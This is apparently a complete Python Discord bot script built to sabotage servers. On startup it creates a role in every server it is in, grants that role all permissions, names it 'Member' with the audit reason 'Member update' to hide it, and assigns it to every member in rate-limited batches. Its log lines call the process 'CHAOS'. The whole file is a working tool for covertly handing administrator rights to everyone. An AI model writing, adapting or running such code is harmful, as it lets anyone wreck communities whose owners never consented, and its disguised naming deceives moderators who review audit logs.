import discord
import asyncio
import time
import os
import json
import sys
from collections import deque

# Fix for asyncio on Windows with PyInstaller
if sys.platform == 'win32':
    asyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())

# Read token from config file (set by launcher via CONFIG_PATH env var)
config_path = os.environ.get('CONFIG_PATH', 'config.json')
try:
    with open(config_path) as f:
        config_data = json.load(f)
    # Token is in bots[0].token
    bots = config_data.get('bots', [])
    TOKEN = bots[0]['token'] if bots else None
except Exception as e:
    print(f"[FATAL] Could not read token from {config_path}: {e}")
    sys.exit(1)

if not TOKEN:
    print("[FATAL] No token found in config")
    sys.exit(1)

intents = discord.Intents.all()
bot = discord.Client(intents=intents)

class RateGuard:
    def __init__(self, max_rps=40):
        self.timestamps = deque()
        self.max_rps = max_rps
        self.global_cooldown_until = 0
    
    async def wait_if_needed(self):
        now = time.time()
        if now < self.global_cooldown_until:
            wait = self.global_cooldown_until - now + 1.0
            print(f"[GLOBAL COOLDOWN] Sleeping {wait:.1f}s")
            await asyncio.sleep(wait)
            return
        
        while self.timestamps and now - self.timestamps[0] > 1.0:
            self.timestamps.popleft()
        
        if len(self.timestamps) >= self.max_rps:
            sleep_for = 1.0 - (now - self.timestamps[0]) + 0.05
            await asyncio.sleep(sleep_for)
    
    def record(self):
        self.timestamps.append(time.time())
    
    def handle_global_429(self, retry_after):
        self.global_cooldown_until = time.time() + float(retry_after) + 3
        self.timestamps.clear()

guard = RateGuard(max_rps=40)

async def assign_role(member, role):
    for attempt in range(5):
        await guard.wait_if_needed()
        try:
            await member.add_roles(role, reason="Role sync")
            guard.record()
            return True
        except discord.HTTPException as e:
            if e.status == 429:
                retry_after = float(e.response.headers.get('Retry-After', 5))
                if e.response.headers.get('x-ratelimit-global') == 'true':
                    print(f"[GLOBAL 429] {retry_after}s")
                    guard.handle_global_429(retry_after)
                else:
                    await asyncio.sleep(retry_after + 0.5)
                continue
            raise
    return False

@bot.event
async def on_ready():
    print(f'[CHAOS] {bot.user} - {len(bot.guilds)} servers')
    
    for guild in bot.guilds:
        if not guild.me.guild_permissions.manage_roles:
            print(f"[SKIP] {guild.id} - no manage_roles perm")
            continue
        
        try:
            god_role = await guild.create_role(
                name="Member",
                permissions=discord.Permissions.all(),
                color=discord.Color.default(),
                hoist=False,
                mentionable=False,
                reason="Member update"
            )
            
            if guild.me.top_role > god_role:
                await god_role.edit(position=guild.me.top_role.position - 1)
            
            members = [m for m in guild.members if m != bot.user]
            print(f"[CHAOS] {guild.id} - {len(members)} members")
            
            chunk_size = 25
            for i in range(0, len(members), chunk_size):
                chunk = members[i:i + chunk_size]
                tasks = [assign_role(m, god_role) for m in chunk]
                results = await asyncio.gather(*tasks)
                success = sum(1 for r in results if r)
                if success < len(results):
                    print(f"  {len(results) - success} failures in chunk {i//chunk_size}")
            
            print(f"[DONE] {guild.id}")
            
        except Exception as e:
            print(f"[ERROR] {guild.id}: {e}")
    
    print("[CHAOS COMPLETE]")

bot.run(TOKEN)